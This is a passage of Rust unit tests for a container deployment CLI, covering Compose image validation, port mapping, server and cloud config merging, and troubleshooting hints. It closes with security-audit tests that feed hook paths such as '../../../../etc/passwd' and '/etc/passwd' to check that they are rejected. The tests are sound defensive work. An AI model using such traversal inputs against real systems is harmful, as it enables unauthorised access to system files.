        let images = collect_compose_image_refs(&root_compose).unwrap();
        let collected: Vec<String> = images.into_iter().map(|image| image.image).collect();

        assert_eq!(
            collected,
            vec![
                "optimum/syncopia-device-api:latest".to_string(),
                "ghcr.io/example/worker:latest".to_string(),
                "jc21/nginx-proxy-manager:latest".to_string(),
            ]
        );
    }

    #[test]
    fn test_parse_docker_hub_image_target_supports_official_namespaced_and_prefixed_images() {
        let official = parse_docker_hub_image_target("postgres:17-alpine").unwrap();
        assert_eq!(official.namespace, None);
        assert_eq!(official.repository, "postgres");
        assert_eq!(official.tag, "17-alpine");

        let namespaced = parse_docker_hub_image_target("optimum/syncopia-device-api").unwrap();
        assert_eq!(namespaced.namespace.as_deref(), Some("optimum"));
        assert_eq!(namespaced.repository, "syncopia-device-api");
        assert_eq!(namespaced.tag, "latest");

        let prefixed =
            parse_docker_hub_image_target("docker.io/optimum/syncopia-website:main").unwrap();
        assert_eq!(prefixed.namespace.as_deref(), Some("optimum"));
        assert_eq!(prefixed.repository, "syncopia-website");
        assert_eq!(prefixed.tag, "main");

        assert!(
            parse_docker_hub_image_target("ghcr.io/optimum/syncopia-device-api:latest").is_none()
        );
    }

    #[test]
    fn test_registry_auth_candidates_ignore_official_public_images() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        let image_env = std::collections::BTreeMap::new();
        std::fs::write(
            &compose_path,
            "services:\n  db:\n    image: postgres:17\n  api:\n    image: optimum/syncopia-api:latest\n  sidecar:\n    image: ghcr.io/acme/sidecar:latest\n",
        )
        .unwrap();

        let candidates = collect_registry_auth_candidate_images(&compose_path, &image_env).unwrap();

        assert_eq!(
            candidates,
            vec![
                "optimum/syncopia-api:latest".to_string(),
                "ghcr.io/acme/sidecar:latest".to_string()
            ]
        );
    }

    #[test]
    fn test_active_stacker_base_url_prefers_logged_in_server_url() {
        let creds = StoredCredentials {
            access_token: "token".to_string(),
            refresh_token: None,
            token_type: "Bearer".to_string(),
            expires_at: chrono::Utc::now() + chrono::Duration::hours(1),
            email: Some("test@example.com".to_string()),
            server_url: Some("https://dev.try.direct/server/stacker/api/v1".to_string()),
            org: None,
            domain: None,
        };

        assert_eq!(
            active_stacker_base_url(&creds),
            "https://dev.try.direct/server/stacker"
        );
    }

    #[test]
    fn test_cloud_config_from_cli_override_info_sets_in_memory_key() {
        let cloud = stacker_client::CloudInfo {
            id: 5,
            user_id: "u1".to_string(),
            name: "htz-5".to_string(),
            provider: "htz".to_string(),
            cloud_token: None,
            cloud_key: None,
            cloud_secret: None,
            save_token: None,
        };

        let config = cloud_config_from_info(&cloud).unwrap();

        assert_eq!(config.provider, CloudProvider::Hetzner);
        assert_eq!(config.key.as_deref(), Some("htz-5"));
        assert_eq!(config.orchestrator, CloudOrchestrator::Remote);
    }

    #[test]
    fn test_cloud_config_from_cli_override_preserves_existing_region_and_size() {
        let existing = CloudConfig {
            provider: CloudProvider::Hetzner,
            orchestrator: CloudOrchestrator::Remote,
            region: Some("nbg1".to_string()),
            size: Some("cpx21".to_string()),
            install_image: None,
            remote_payload_file: None,
            ssh_key: None,
            key: None,
            server: None,
            public_ports: Vec::new(),
        };
        let cloud = stacker_client::CloudInfo {
            id: 5,
            user_id: "u1".to_string(),
            name: "htz-5".to_string(),
            provider: "htz".to_string(),
            cloud_token: None,
            cloud_key: None,
            cloud_secret: None,
            save_token: None,
        };

        let config = merge_cloud_config_from_info(Some(&existing), &cloud).unwrap();

        assert_eq!(config.key.as_deref(), Some("htz-5"));
        assert_eq!(config.region.as_deref(), Some("nbg1"));
        assert_eq!(config.size.as_deref(), Some("cpx21"));
    }

    #[test]
    fn test_validate_compose_images_for_deploy_reports_missing_docker_hub_image_before_deploy() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        let image_env = std::collections::BTreeMap::new();
        std::fs::write(
            &compose_path,
            "services:\n  api:\n    image: optimum/syncopia-device-api:latest\n  worker:\n    image: ghcr.io/example/worker:latest\n  proxy:\n    image: jc21/nginx-proxy-manager:latest\n",
        )
        .unwrap();

        let err = validate_compose_images_for_deploy_with_checker(
            &compose_path,
            &image_env,
            None,
            |target| {
                Ok(if target.repository == "syncopia-device-api" {
                    DockerHubImageCheckResult::Missing
                } else {
                    DockerHubImageCheckResult::Available
                })
            },
        )
        .unwrap_err();

        let message = err.to_string();
        assert!(message.contains("Compose image preflight failed"));
        assert!(message.contains("docker.io/optimum/syncopia-device-api:latest"));
        assert!(message.contains("service 'api'"));
        assert!(!message.contains("ghcr.io/example/worker:latest"));
    }

    #[test]
    fn test_required_image_platform_for_deploy_target_only_enforces_remote_linux_amd64() {
        assert_eq!(
            required_image_platform_for_deploy_target(&DeployTarget::Local),
            None
        );
        assert_eq!(
            required_image_platform_for_deploy_target(&DeployTarget::Cloud),
            Some(RequiredImagePlatform::linux_amd64())
        );
        assert_eq!(
            required_image_platform_for_deploy_target(&DeployTarget::Server),
            Some(RequiredImagePlatform::linux_amd64())
        );
    }

    #[test]
    fn test_validate_compose_images_for_deploy_reports_missing_required_platform_before_remote_deploy(
    ) {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        let image_env = std::collections::BTreeMap::new();
        let required_platform = RequiredImagePlatform::linux_amd64();
        std::fs::write(
            &compose_path,
            "services:
  api:
    image: optimum/syncopia-device-api:latest
  proxy:
    image: jc21/nginx-proxy-manager:latest
",
        )
        .unwrap();

        let err = validate_compose_images_for_deploy_with_checker(
            &compose_path,
            &image_env,
            Some(&required_platform),
            |target| {
                Ok(if target.repository == "syncopia-device-api" {
                    DockerHubImageCheckResult::MissingPlatform {
                        required: required_platform.clone(),
                        available: vec!["linux/arm64".to_string()],
                    }
                } else {
                    DockerHubImageCheckResult::Available
                })
            },
        )
        .unwrap_err();

        let message = err.to_string();
        assert!(message.contains("required platform linux/amd64"));
        assert!(message.contains("available platforms: linux/arm64"));
        assert!(message.contains("docker.io/optimum/syncopia-device-api:latest"));
        assert!(message.contains("service 'api'"));
    }

    #[test]
    fn test_resolve_compose_image_reference_supports_plain_default_and_required_forms() {
        let mut image_env = std::collections::BTreeMap::new();
        image_env.insert(
            "WEBSITE_IMAGE".to_string(),
            "optimum/syncopia-website".to_string(),
        );

        assert_eq!(
            resolve_compose_image_reference("${WEBSITE_IMAGE}:latest", &image_env).unwrap(),
            "optimum/syncopia-website:latest"
        );
        assert_eq!(
            resolve_compose_image_reference(
                "${DEVICE_API_IMAGE:-syncopia/device-api:dev}",
                &image_env
            )
            .unwrap(),
            "syncopia/device-api:dev"
        );
        assert_eq!(
            resolve_compose_image_reference(
                "${WEBSITE_IMAGE:?Set WEBSITE_IMAGE to a published website image}:latest",
                &image_env
            )
            .unwrap(),
            "optimum/syncopia-website:latest"
        );
    }

    #[test]
    fn test_resolve_compose_image_reference_errors_for_missing_required_variable() {
        let image_env = std::collections::BTreeMap::new();
        let err = resolve_compose_image_reference(
            "${WEBSITE_IMAGE:?Set WEBSITE_IMAGE to a published website image}:latest",
            &image_env,
        )
        .unwrap_err();
        assert!(err.contains("Set WEBSITE_IMAGE to a published website image"));
    }

    #[test]
    fn test_validate_compose_images_for_deploy_resolves_environment_images_before_checking() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("docker-compose.yml");
        let mut image_env = std::collections::BTreeMap::new();
        image_env.insert(
            "WEBSITE_IMAGE".to_string(),
            "optimum/syncopia-website".to_string(),
        );
        std::fs::write(
            &compose_path,
            "services:\n  website:\n    image: ${WEBSITE_IMAGE}:latest\n  proxy:\n    image: jc21/nginx-proxy-manager:latest\n",
        )
        .unwrap();

        let err = validate_compose_images_for_deploy_with_checker(
            &compose_path,
            &image_env,
            None,
            |target| {
                Ok(if target.repository == "syncopia-website" {
                    DockerHubImageCheckResult::Missing
                } else {
                    DockerHubImageCheckResult::Available
                })
            },
        )
        .unwrap_err();

        let message = err.to_string();
        assert!(message.contains("docker.io/optimum/syncopia-website:latest"));
        assert!(message.contains("service 'website'"));
    }

    #[test]
    fn test_extract_compose_public_port_specs_resolves_env_defaults() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("compose.yml");
        std::fs::write(
            &compose_path,
            r#"
services:
  coolify:
    image: coollabsio/coolify:latest
    ports:
      - "${APP_PORT:-8000}:8080"
      - "127.0.0.1:5432:5432"
      - "53:53/udp"
  soketi:
    image: coollabsio/coolify-realtime:1.0.13
    ports:
      - "${SOKETI_PORT:-6001}:6001"
      - "6002:6002"
  api:
    image: example/api:latest
    ports:
      - target: 9000
        published: "${API_PORT:-19000}"
        protocol: tcp
"#,
        )
        .unwrap();

        let env = std::collections::BTreeMap::new();
        let ports = extract_compose_public_port_specs(&compose_path, &env).unwrap();

        assert_eq!(
            ports,
            vec!["8000:8080", "6001:6001", "6002:6002", "19000:9000"]
        );
    }

    #[test]
    fn test_merge_compose_public_ports_into_app_config_prevents_default_custom_port() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("compose.yml");
        std::fs::write(
            &compose_path,
            r#"
services:
  coolify:
    image: coollabsio/coolify:latest
    ports:
      - "${APP_PORT:-8000}:8080"
"#,
        )
        .unwrap();
        let mut config = StackerConfig::from_str(
            "name: coolify\napp:\n  type: custom\n  image: coollabsio/coolify:latest\n",
        )
        .unwrap();
        let env = std::collections::BTreeMap::new();

        merge_compose_public_ports_into_app_config(&mut config, &compose_path, &env).unwrap();

        assert_eq!(config.app.ports, vec!["8000:8080"]);
    }

    #[test]
    fn test_compose_public_ports_flow_into_project_body_shared_ports() {
        let dir = TempDir::new().unwrap();
        let compose_path = dir.path().join("compose.yml");
        std::fs::write(
            &compose_path,
            r#"
services:
  coolify:
    image: coollabsio/coolify:latest
    ports:
      - "${APP_PORT:-8000}:8080"
"#,
        )
        .unwrap();
        let mut config = StackerConfig::from_str(
            "name: coolify\napp:\n  type: custom\n  image: coollabsio/coolify:latest\n",
        )
        .unwrap();
        let env = std::collections::BTreeMap::new();

        merge_compose_public_ports_into_app_config(&mut config, &compose_path, &env).unwrap();
        let project_body = crate::cli::stacker_client::build_project_body(&config);

        assert_eq!(
            project_body["custom"]["web"][0]["shared_ports"],
            serde_json::json!([{"host_port": "8000", "container_port": "8080"}])
        );
    }

    #[test]
    fn test_hydrate_server_deploy_config_from_lock_uses_server_lock() {
        let dir = TempDir::new().unwrap();
        let mut config = StackerConfig::from_str(
            "name: demo\napp:\n  type: custom\n  image: ghcr.io/example/demo:latest\ndeploy:\n  target: server\n",
        )
        .unwrap();
        let server_lock = DeploymentLock::for_server(&ServerConfig {
            host: "192.0.2.20".to_string(),
            user: "deploy".to_string(),
            ssh_key: Some(PathBuf::from("/tmp/id_ed25519")),
            port: 2200,
        });
        server_lock.save(dir.path()).unwrap();

        hydrate_server_deploy_config_from_lock(dir.path(), &mut config, DeployTarget::Server)
            .unwrap();

        let server_cfg = config.deploy.server.expect("server config from lock");
        assert_eq!(server_cfg.host, "192.0.2.20");
        assert_eq!(server_cfg.user, "deploy");
        assert_eq!(server_cfg.port, 2200);
        assert_eq!(server_cfg.ssh_key, Some(PathBuf::from("/tmp/id_ed25519")));
    }

    #[test]
    fn test_hydrate_server_deploy_config_from_lock_keeps_existing_config() {
        let dir = TempDir::new().unwrap();
        let mut config = StackerConfig::from_str(
            "name: demo\napp:\n  type: custom\n  image: ghcr.io/example/demo:latest\ndeploy:\n  target: server\n  server:\n    host: 198.51.100.10\n    user: root\n    port: 22\n",
        )
        .unwrap();
        let server_lock = DeploymentLock::for_server(&ServerConfig {
            host: "192.0.2.20".to_string(),
            user: "deploy".to_string(),
            ssh_key: Some(PathBuf::from("/tmp/id_ed25519")),
            port: 2200,
        });
        server_lock.save(dir.path()).unwrap();

        hydrate_server_deploy_config_from_lock(dir.path(), &mut config, DeployTarget::Server)
            .unwrap();

        let server_cfg = config.deploy.server.expect("existing server config");
        assert_eq!(server_cfg.host, "198.51.100.10");
        assert_eq!(server_cfg.user, "root");
        assert_eq!(server_cfg.port, 22);
        assert!(server_cfg.ssh_key.is_none());
    }

    // ── GH #213: existing-server onboarding via CLI flags ──

    fn overrides_with_server(
        host: Option<&str>,
        user: Option<&str>,
        ssh_key: Option<&str>,
    ) -> RemoteDeployOverrides {
        RemoteDeployOverrides {
            project_name: None,
            key_name: None,
            key_id: None,
            server_name: None,
            server_host: host.map(String::from),
            server_user: user.map(String::from),
            server_ssh_key: ssh_key.map(String::from),
        }
    }

    #[test]
    fn test_cli_server_overrides_create_server_config_from_flags() {
        // No deploy.server in the file — the flags alone must produce one.
        let mut config = StackerConfig::from_str(
            "name: demo\napp:\n  type: custom\n  image: ghcr.io/example/demo:latest\ndeploy:\n  target: server\n",
        )
        .unwrap();
        assert!(config.deploy.server.is_none());

        let overrides =
            overrides_with_server(Some("1.2.3.4"), Some("deploy"), Some("~/.ssh/id_ed25519"));
        hydrate_server_deploy_config_from_cli_overrides(&mut config, &overrides);

        let server = config
            .deploy
            .server
            .expect("flags should create server config");
        assert_eq!(server.host, "1.2.3.4");
        assert_eq!(server.user, "deploy");
        assert_eq!(server.ssh_key, Some(PathBuf::from("~/.ssh/id_ed25519")));
        assert_eq!(server.port, 22, "port should fall back to the default");
    }

    #[test]
    fn test_cli_server_host_only_uses_default_user() {
        let mut config = StackerConfig::from_str(
            "name: demo\napp:\n  type: custom\n  image: ghcr.io/example/demo:latest\ndeploy:\n  target: server\n",
        )
        .unwrap();

        let overrides = overrides_with_server(Some("203.0.113.7"), None, None);
        hydrate_server_deploy_config_from_cli_overrides(&mut config, &overrides);

        let server = config.deploy.server.expect("server config");
        assert_eq!(server.host, "203.0.113.7");
        assert_eq!(server.user, "root", "default SSH user");
        assert!(server.ssh_key.is_none());
    }

    #[test]
    fn test_cli_server_overrides_merge_over_existing_config() {
        // Only --server-user given: host from stacker.yml is preserved.
        let mut config = StackerConfig::from_str(
            "name: demo\napp:\n  type: custom\n  image: ghcr.io/example/demo:latest\ndeploy:\n  target: server\n  server:\n    host: 198.51.100.10\n    user: root\n    port: 2222\n",
        )
        .unwrap();

        let overrides = overrides_with_server(None, Some("ubuntu"), None);
        hydrate_server_deploy_config_from_cli_overrides(&mut config, &overrides);

        let server = config.deploy.server.expect("server config");
        assert_eq!(server.host, "198.51.100.10", "existing host preserved");
        assert_eq!(server.user, "ubuntu", "user overridden by flag");
        assert_eq!(server.port, 2222, "existing non-default port preserved");
    }

    #[test]
    fn test_cli_server_overrides_noop_without_flags() {
        let mut config = StackerConfig::from_str(
            "name: demo\napp:\n  type: custom\n  image: ghcr.io/example/demo:latest\ndeploy:\n  target: server\n",
        )
        .unwrap();

        hydrate_server_deploy_config_from_cli_overrides(
            &mut config,
            &overrides_with_server(None, None, None),
        );
        assert!(
            config.deploy.server.is_none(),
            "no server flags ⇒ config untouched"
        );
    }

    #[test]
    fn test_coolify_project_compose_ports_define_cloud_firewall_ports() {
        let dir = TempDir::new().unwrap();
        let compose_dir = dir.path().join("docker/production");
        std::fs::create_dir_all(&compose_dir).unwrap();
        let compose_path = compose_dir.join("compose.yml");
        std::fs::write(
            &compose_path,
            r#"
services:
  coolify:
    image: "${REGISTRY_URL:-ghcr.io}/coollabsio/coolify:${LATEST_IMAGE:-latest}"
    container_name: coolify
    ports:
      - "${APP_PORT:-8000}:8080"
    expose:
      - "8080"
    depends_on:
      postgres:
        condition: service_healthy
      redis:
        condition: service_healthy
      soketi:
        condition: service_healthy
  postgres:
    image: postgres:15-alpine
    container_name: coolify-db
  redis:
    image: redis:7-alpine
    container_name: coolify-redis
  soketi:
    image: "${REGISTRY_URL:-ghcr.io}/coollabsio/coolify-realtime:1.0.13"
    container_name: coolify-realtime
    ports:
      - "${SOKETI_PORT:-6001}:6001"
      - "6002:6002"
"#,
        )
        .unwrap();

        let mut config = StackerConfig::from_str(
            r#"
name: coolify
project:
  identity: coolify
app:
  type: custom
  image: "coollabsio/coolify:latest"
proxy:
  type: nginx-proxy-manager
  auto_detect: false
deploy:
  target: cloud
  cloud:
    provider: hetzner
    region: fsn1
    size: cpx22
environments:
  production:
    compose_file: docker/production/compose.yml
monitoring:
  status_panel: true
"#,
        )
        .unwrap()
        .with_resolved_deploy_target(None)
        .unwrap();

        let (_, environment_config) = config
            .resolve_environment_config(Some("production"))
            .unwrap()
            .unwrap();
        if let Some(compose_file) = environment_config.compose_file {
            config.deploy.compose_file = Some(compose_file);
        }

        let env = build_image_env_lookup(dir.path(), &config).unwrap();
        merge_compose_public_ports_into_app_config(&mut config, &compose_path, &env).unwrap();
        let project_body = crate::cli::stacker_client::build_project_body(&config);
        let shared_ports = project_body["custom"]["web"][0]["shared_ports"]
            .as_array()
            .unwrap();

        assert_eq!(
            shared_ports,
            &vec![
                serde_json::json!({"host_port": "8000", "container_port": "8080"}),
                serde_json::json!({"host_port": "6001", "container_port": "6001"}),
                serde_json::json!({"host_port": "6002", "container_port": "6002"}),
            ]
        );
        assert!(shared_ports
            .iter()
            .all(|port| port["host_port"].as_str() != Some("8080")));
        assert!(project_body["custom"]["feature"]
            .as_array()
            .unwrap()
            .is_empty());

        let deploy_form = crate::cli::stacker_client::build_deploy_form(&config);
        assert!(deploy_form["stack"]["extended_features"]
            .as_array()
            .unwrap()
            .contains(&serde_json::json!("nginx_proxy_manager")));
        assert!(deploy_form["stack"]["integrated_features"]
            .as_array()
            .unwrap()
            .contains(&serde_json::json!("statuspanel")));
    }

    #[test]
    fn test_parse_deploy_target_valid() {
        assert_eq!(parse_deploy_target("local").unwrap(), DeployTarget::Local);
        assert_eq!(parse_deploy_target("cloud").unwrap(), DeployTarget::Cloud);
        assert_eq!(parse_deploy_target("server").unwrap(), DeployTarget::Server);
        assert_eq!(parse_deploy_target("LOCAL").unwrap(), DeployTarget::Local);
    }

    #[test]
    fn test_parse_deploy_target_invalid() {
        let result = parse_deploy_target("kubernetes");
        assert!(result.is_err());
        let err = format!("{}", result.unwrap_err());
        assert!(err.contains("Unknown deploy target"));
    }

    #[test]
    fn test_extract_missing_image_from_manifest_error() {
        let reason = "manifest for optimum/optimumcode:latest not found: manifest unknown";
        let image = extract_missing_image(reason);
        assert_eq!(image.as_deref(), Some("optimum/optimumcode:latest"));
    }

    #[test]
    fn test_fallback_hints_for_manifest_unknown() {
        let hints = fallback_troubleshooting_hints(
            "docker compose failed: manifest for optimum/optimumcode:latest not found: manifest unknown"
        );
        assert!(hints.iter().any(|h| h.contains("Image pull failed")));
        assert!(hints
            .iter()
            .any(|h| h.contains("docker build -t optimum/optimumcode:latest .")));
    }

    #[test]
    fn test_fallback_hints_for_port_conflict() {
        let hints = fallback_troubleshooting_hints(
            "failed to set up container networking: driver failed programming external connectivity on endpoint app: Bind for 0.0.0.0:3000 failed: port is already allocated"
        );
        assert!(hints.iter().any(|h| h.contains("Port conflict")));
        assert!(hints.iter().any(|h| h.contains("lsof -nP -iTCP:3000")));
    }

    #[test]
    fn test_fallback_hints_for_precheck_port_conflict() {
        // Regression: the ingress-port precheck marker (exit 42) produced no
        // hints, so the failure fell through to the unclassified internal
        // error path in the CLI verdict.
        let hints = fallback_troubleshooting_hints(
            "PRECHECK_PORT_CONFLICT\nRequired ingress ports 80, 443, or 81 are already occupied.",
        );
        assert!(
            hints.iter().any(|h| h.contains("Port conflict")),
            "precheck marker should yield port-conflict hints: {hints:?}"
        );
    }

    #[test]
    fn test_fallback_hints_for_orphan_containers() {
        let hints = fallback_troubleshooting_hints(
            "Found orphan containers ([stackerdb]) for this project",
        );
        assert!(hints.iter().any(|h| h.contains("--remove-orphans")));
    }

    #[test]
    fn test_fallback_hints_for_remote_orchestrator_html_404() {
        let hints = fallback_troubleshooting_hints(
            "Remote orchestrator request failed: HTTP error: User Service error (404): <!DOCTYPE html><html><head><title>Page not found</title></head>"
        );
        assert!(hints.iter().any(|h| h.contains("URL looks incorrect")));
        assert!(hints.iter().any(|h| h.contains("/server/user/auth/login")));
    }

    #[test]
    fn test_ensure_env_file_is_created_when_missing() {
        let dir = TempDir::new().unwrap();
        let config =
            StackerConfig::from_str("name: env-app\napp:\n  type: static\nenv_file: .env\n")
                .unwrap();
        std::fs::write(dir.path().join(".env.example"), "APP_ENV=production\n").unwrap();

        ensure_env_file_if_needed(&config, dir.path()).unwrap();

        let env_path = dir.path().join(".env");
        assert!(env_path.exists());
        let content = std::fs::read_to_string(&env_path).unwrap();
        assert!(content.contains("APP_ENV=production"));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(env_path).unwrap().permissions().mode() & 0o777,
                0o600
            );
        }
    }

    // ── Progress / health-check helpers ──────────────

    #[test]
    fn test_parse_container_statuses_json_array() {
        let json = r#"[
            {"State": "running", "Name": "app"},
            {"State": "running", "Name": "db"},
            {"State": "exited", "Name": "worker"}
        ]"#;
        let (running, total) = parse_container_statuses(json).unwrap();
        assert_eq!(running, 2);
        assert_eq!(total, 3);
    }

    #[test]
    fn test_parse_container_statuses_ndjson() {
        let json = "{\"State\": \"running\", \"Name\": \"app\"}\n{\"State\": \"running\", \"Name\": \"db\"}";
        let (running, total) = parse_container_statuses(json).unwrap();
        assert_eq!(running, 2);
        assert_eq!(total, 2);
    }

    #[test]
    fn test_parse_container_statuses_empty() {
        let (running, total) = parse_container_statuses("[]").unwrap();
        assert_eq!(running, 0);
        assert_eq!(total, 0);
    }

    #[test]
    fn test_is_terminal_statuses() {
        assert!(is_terminal("completed"));
        assert!(is_terminal("failed"));
        assert!(is_terminal("cancelled"));
        assert!(is_terminal("error"));
        assert!(is_terminal("paused"));
        assert!(!is_terminal("in_progress"));
        assert!(!is_terminal("pending"));
        assert!(!is_terminal("wait_start"));
    }

    #[test]
    fn test_deploy_result_has_watch_fields() {
        let result = DeployResult {
            target: DeployTarget::Cloud,
            message: "test".to_string(),
            server_ip: None,
            deployment_id: Some(42),
            project_id: Some(7),
            server_name: None,
        };
        assert_eq!(result.deployment_id, Some(42));
        assert_eq!(result.project_id, Some(7));
    }

    #[test]
    fn test_cloud_provider_from_code() {
        // Short codes
        assert_eq!(
            cloud_provider_from_code("htz"),
            Some(CloudProvider::Hetzner)
        );
        assert_eq!(
            cloud_provider_from_code("do"),
            Some(CloudProvider::Digitalocean)
        );
        assert_eq!(cloud_provider_from_code("aws"), Some(CloudProvider::Aws));
        assert_eq!(cloud_provider_from_code("lo"), Some(CloudProvider::Linode));
        assert_eq!(cloud_provider_from_code("vu"), Some(CloudProvider::Vultr));
        // Full names
        assert_eq!(
            cloud_provider_from_code("hetzner"),
            Some(CloudProvider::Hetzner)
        );
        assert_eq!(
            cloud_provider_from_code("digitalocean"),
            Some(CloudProvider::Digitalocean)
        );
        assert_eq!(
            cloud_provider_from_code("linode"),
            Some(CloudProvider::Linode)
        );
        assert_eq!(
            cloud_provider_from_code("vultr"),
            Some(CloudProvider::Vultr)
        );
        // Case insensitive
        assert_eq!(
            cloud_provider_from_code("HTZ"),
            Some(CloudProvider::Hetzner)
        );
        assert_eq!(cloud_provider_from_code("AWS"), Some(CloudProvider::Aws));
        // Unknown
        assert_eq!(cloud_provider_from_code("unknown"), None);
        assert_eq!(cloud_provider_from_code(""), None);
    }

    #[test]
    fn test_with_watch_flags() {
        let cmd = DeployCommand::new(None, None, false, false).with_watch(false, false);
        assert_eq!(cmd.watch, None); // auto

        let cmd = DeployCommand::new(None, None, false, false).with_watch(true, false);
        assert_eq!(cmd.watch, Some(true));

        let cmd = DeployCommand::new(None, None, false, false).with_watch(false, true);
        assert_eq!(cmd.watch, Some(false));

        // --no-watch wins over --watch
        let cmd = DeployCommand::new(None, None, false, false).with_watch(true, true);
        assert_eq!(cmd.watch, Some(false));
    }

    // ── deploy_single_service compose-injection tests ────────────────────────
    // These tests verify the compose-mutation step that deploy_single_service
    // performs before sending compose content to the agent.

    use crate::cli::compose_service_sync::inject_npm_proxy_network;
    use crate::cli::config_parser::{DomainConfig, ProxyConfig, ProxyType, SslMode};

    fn npm_proxy_for(upstream: &str) -> ProxyConfig {
        ProxyConfig {
            proxy_type: ProxyType::NginxProxyManager,
            auto_detect: false,
            domains: vec![DomainConfig {
                domain: "app.example.com".into(),
                ssl: SslMode::Auto,
                upstream: upstream.to_string(),
            }],
            config: None,
        }
    }

    #[test]
    fn deploy_single_service_compose_injection_adds_default_network_for_proxied_service() {
        let compose_yaml =
            "services:\n  api:\n    image: myapp:latest\n    ports:\n      - \"3000:3000\"\n";
        let mut doc: serde_yaml::Value = serde_yaml::from_str(compose_yaml).unwrap();

        let changed = inject_npm_proxy_network(&mut doc, "api", &npm_proxy_for("api:3000"));

        assert!(changed, "proxied service should trigger injection");
        let serialized = serde_yaml::to_string(&doc).unwrap();
        assert!(
            serialized.contains("default_network"),
            "injected compose should contain default_network:\n{serialized}"
        );
        assert!(
            serialized.contains("external: true") || serialized.contains("external: 'true'"),
            "default_network must be declared external:\n{serialized}"
        );
    }

    #[test]
    fn deploy_single_service_compose_injection_skips_non_proxied_service() {
        let compose_yaml = "services:\n  smtp:\n    image: trydirect/smtp\n";
        let mut doc: serde_yaml::Value = serde_yaml::from_str(compose_yaml).unwrap();

        // proxy points to "api", not "smtp"
        let changed = inject_npm_proxy_network(&mut doc, "smtp", &npm_proxy_for("api:3000"));

        assert!(!changed, "non-proxied service should not trigger injection");
        let serialized = serde_yaml::to_string(&doc).unwrap();
        assert!(
            !serialized.contains("default_network"),
            "unmodified compose should not contain default_network:\n{serialized}"
        );
    }

    #[test]
    fn deploy_single_service_compose_injection_skips_when_no_stacker_config() {
        // When stacker_config is None (no stacker.yml present), deploy_single_service
        // passes the original compose_content unchanged. Verify inject is a no-op
        // when the proxy config has no domains.
        let proxy = ProxyConfig::default(); // proxy_type: None, no domains
        let compose_yaml = "services:\n  web:\n    image: nginx:latest\n";
        let mut doc: serde_yaml::Value = serde_yaml::from_str(compose_yaml).unwrap();

        let changed = inject_npm_proxy_network(&mut doc, "web", &proxy);
        assert!(!changed);
    }

    // ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    // Security-audit follow-up tests — shell hook execution.
    //
    // These tests are written FIRST (TDD): they encode the intended
    // post-fix behaviour and MUST fail against the current code.
    // The fixes in `run_hook` (deploy.rs) + new path/content validators
    // flip them to green.
    //
    // Coverage:
    //   * C3 — path traversal / absolute / symlink rejected
    //   * C1 — validate_shell_scripts wired into pre_build, post_deploy,
    //          and on_failure paths
    //   * H1 — post_deploy / on_failure hook failures no longer swallowed
    // ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

    /// Mock executor that returns a non-zero exit when invoked with `sh`.
    /// Used to verify hook failure propagation (H1).
    struct ShFailureMockExecutor {
        calls: Mutex<Vec<(String, Vec<String>)>>,
        default_output: CommandOutput,
        sh_output: CommandOutput,
    }

    impl ShFailureMockExecutor {
        fn with_sh_failure(exit_code: i32, stderr: &str) -> Self {
            Self {
                calls: Mutex::new(Vec::new()),
                default_output: CommandOutput {
                    exit_code: 0,
                    stdout: "ok".to_string(),
                    stderr: String::new(),
                },
                sh_output: CommandOutput {
                    exit_code,
                    stdout: String::new(),
                    stderr: stderr.to_string(),
                },
            }
        }
    }

    impl CommandExecutor for ShFailureMockExecutor {
        fn execute(&self, program: &str, args: &[&str]) -> Result<CommandOutput, CliError> {
            self.calls.lock().unwrap().push((
                program.to_string(),
                args.iter().map(|s| s.to_string()).collect(),
            ));
            if program == "sh" {
                Ok(self.sh_output.clone())
            } else {
                Ok(self.default_output.clone())
            }
        }
    }

    /// Helper: count `sh` calls recorded by a MockExecutor.
    fn sh_calls_of(executor: &MockExecutor) -> Vec<(String, Vec<String>)> {
        executor
            .calls
            .lock()
            .unwrap()
            .iter()
            .filter(|(p, _)| p == "sh")
            .cloned()
            .collect()
    }

    /// C3: a hook path containing `..` must be refused BEFORE execution,
    /// even when the resolved path exists on disk. We point the hook at
    /// `/etc/passwd` via traversal — current code executes it; the fix
    /// must reject the path and never reach the executor.
    #[test]
    fn test_hook_path_relative_traversal_rejected() {
        let config = "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: ../../../../etc/passwd\n";
        let dir = setup_local_project(&[("index.html", "<h1>hi</h1>"), ("stacker.yml", config)]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Relative path traversal in hook must be rejected, got Ok"
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "No sh call may be made for a traversal-rejected hook, got: {:?}",
            sh_calls_of(&executor)
        );
    }

    /// C3: an absolute hook path must be refused — hook scripts must live
    /// inside the project directory.
    #[test]
    fn test_hook_path_absolute_rejected() {
        let config =
            "name: test-app\napp:\n  type: static\n  path: .\nhooks:\n  pre_build: /etc/passwd\n";
        let dir = setup_local_project(&[("index.html", "<h1>hi</h1>"), ("stacker.yml", config)]);
        let executor = MockExecutor::success();

        let result = run_deploy(
            dir.path(),
            None,
            Some("local"),
            false,
            false,
            false,
            &executor,
            &RemoteDeployOverrides::default(),
            "runc",
        );

        assert!(
            result.is_err(),
            "Absolute hook path must be rejected, got Ok"
        );
        assert!(
            sh_calls_of(&executor).is_empty(),
            "No sh call may be made for an absolute-path hook, got: {:?}",
            sh_calls_of(&executor)
        );
    }

    /// C3: a symlink inside the project pointing OUTSIDE the project must
    /// be refused. `script_path.exists()` follows symlinks today and the
    /// hook would be executed; the fix must use `symlink_metadata` and
    /// reject.
    #[cfg(unix)]
    #[test]
    fn test_hook_path_symlink_to_outside_project_rejected() {
        use std::os::unix::fs::symlink;

        let config =
